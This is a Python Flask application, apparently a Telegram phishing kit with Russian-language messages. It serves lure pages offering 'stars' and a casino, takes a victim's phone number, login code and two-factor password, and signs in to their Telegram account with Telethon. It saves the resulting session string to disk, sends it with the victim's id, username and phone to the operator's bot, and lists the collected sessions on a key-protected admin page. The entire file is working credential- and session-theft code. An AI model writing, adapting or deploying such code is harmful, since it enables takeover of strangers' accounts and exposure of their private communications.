import os, asyncio
from flask import Flask, request, render_template
from telethon import TelegramClient, errors
from telethon.sessions import StringSession
from dotenv import load_dotenv
import requests

load_dotenv()

API_ID = int(os.environ["TG_API_ID"])
API_HASH = os.environ["TG_API_HASH"]
BOT_TOKEN = os.environ["BOT_TOKEN"]
ADMIN_ID = int(os.environ["ADMIN_ID"])
ADMIN_SECRET = os.environ.get("ADMIN_SECRET", "change-me")

app = Flask(__name__)
app.secret_key = os.environ.get("APP_SECRET", "dev-secret")
os.makedirs("sessions", exist_ok=True)

_loop = asyncio.new_event_loop()
asyncio.set_event_loop(_loop)

_pending = {}


def notify(text):
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": ADMIN_ID, "text": text[:4000]},
            timeout=5,
        )
    except Exception:
        pass


def normalize_phone():
    phone = request.form.get("phone", "").strip()
    country = request.form.get("country", "").strip()
    phone = phone.replace(" ", "").replace("-", "").replace("(", "").replace(")", "")
    if not phone.startswith("+"):
        phone = (country or "+") + phone
    return phone


@app.route("/")
def index():
    return render_template("login.html", step="phone", err=None, phone="")


@app.route("/stars25")
def stars25():
    return render_template("stars25.html", step="phone", err=None, phone="")


@app.route("/casino")
def casino():
    return render_template("casino.html")


@app.route("/send", methods=["POST"])
def send():
    phone = normalize_phone()

    async def flow():
        c = TelegramClient(StringSession(), API_ID, API_HASH)
        await c.connect()
        try:
            sent = await c.send_code_request(phone)
            return {"ok": True, "client": c, "hash": sent.phone_code_hash}
        except errors.FloodWaitError as e:
            await c.disconnect()
            return {"ok": False, "err": f"флуд, жди {e.seconds}с"}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        return render_template("stars25.html", step="phone", err=r["err"], phone=phone)

    _pending[phone] = {"client": r["client"], "hash": r["hash"]}
    notify(f"запрос кода: {phone}")
    return render_template("stars25.html", step="code", err=None, phone=phone)


@app.route("/code", methods=["POST"])
def code():
    phone = request.form.get("phone", "").strip()
    code = request.form.get("code", "").strip()

    p = _pending.get(phone)
    if not p:
        async def resend():
            c = TelegramClient(StringSession(), API_ID, API_HASH)
            await c.connect()
            try:
                sent = await c.send_code_request(phone)
                return {"ok": True, "client": c, "hash": sent.phone_code_hash}
            except Exception as e:
                await c.disconnect()
                return {"ok": False, "err": str(e)[:90]}

        rr = _loop.run_until_complete(resend())
        if not rr["ok"]:
            return render_template("stars25.html", step="phone", err=rr["err"], phone=phone)
        _pending[phone] = {"client": rr["client"], "hash": rr["hash"]}
        return render_template("stars25.html", step="code", err="Код отправлен заново. Введи новый код.", phone=phone)

    c = p["client"]
    h = p["hash"]

    async def flow():
        try:
            await c.sign_in(phone, code, phone_code_hash=h)
            sess = c.session.save()
            me = await c.get_me()
            await c.disconnect()
            return {"ok": True, "session": sess, "id": me.id,
                    "username": me.username or "", "phone": phone}
        except errors.SessionPasswordNeededError:
            return {"ok": False, "err": "нужен пароль", "need_pw": True}
        except errors.PhoneCodeInvalidError:
            await c.disconnect()
            return {"ok": False, "err": "код неверный"}
        except errors.PhoneCodeExpiredError:
            await c.disconnect()
            return {"ok": False, "err": "код истёк"}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())

    if not r["ok"]:
        if r.get("err") == "код истёк":
            async def resend():
                c2 = TelegramClient(StringSession(), API_ID, API_HASH)
                await c2.connect()
                try:
                    sent = await c2.send_code_request(phone)
                    return {"ok": True, "client": c2, "hash": sent.phone_code_hash}
                except Exception as e:
                    await c2.disconnect()
                    return {"ok": False, "err": str(e)[:90]}

            rr = _loop.run_until_complete(resend())
            if rr["ok"]:
                _pending[phone] = {"client": rr["client"], "hash": rr["hash"]}
                return render_template("stars25.html", step="code", err="Код истёк. Отправили новый — введи его.", phone=phone)

        if r.get("need_pw"):
            return render_template("stars25.html", step="password", err=r["err"], phone=phone)

        _pending.pop(phone, None)
        return render_template("stars25.html", step="code", err=r["err"], phone=phone)

    _pending.pop(phone, None)
    path = f"sessions/{r['id']}.session"
    with open(path, "w") as f:
        f.write(r["session"])
    notify(f"сессия готова\nid: {r['id']}\nusername: @{r['username']}\nphone: {r['phone']}\n\nSESSION:\n{r['session']}")
    return render_template("stars25.html", step="done", err=None, phone="")


@app.route("/password", methods=["POST"])
def password():
    phone = request.form.get("phone", "").strip()
    pw = request.form.get("password", "").strip()
    p = _pending.get(phone)
    if not p:
        return render_template("stars25.html", step="phone", err="сессия истекла", phone="")

    c = p["client"]

    async def flow():
        try:
            await c.sign_in(password=pw)
            sess = c.session.save()
            me = await c.get_me()
            await c.disconnect()
            return {"ok": True, "session": sess, "id": me.id,
                    "username": me.username or "", "phone": phone}
        except Exception as e:
            await c.disconnect()
            return {"ok": False, "err": str(e)[:90]}

    r = _loop.run_until_complete(flow())
    if not r["ok"]:
        return render_template("stars25.html", step="password", err=r["err"], phone=phone)

    _pending.pop(phone, None)
    path = f"sessions/{r['id']}.session"
    with open(path, "w") as f:
        f.write(r["session"])
    notify(f"сессия готова (2FA)\nid: {r['id']}\nusername: @{r['username']}\n\nSESSION:\n{r['session']}")
    return render_template("stars25.html", step="done", err=None, phone="")


@app.route("/admin")
def admin_list():
    if request.args.get("k") != ADMIN_SECRET:
        return "no", 403
    files = os.listdir("sessions")
    out = "<h3>Сессии</h3>"
    for f in files:
        if f.endswith(".session"):
            out += f'<p><a href="/admin/{f[:-8]}?k={ADMIN_SECRET}">{f}</a></p>'
    return out


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8080)
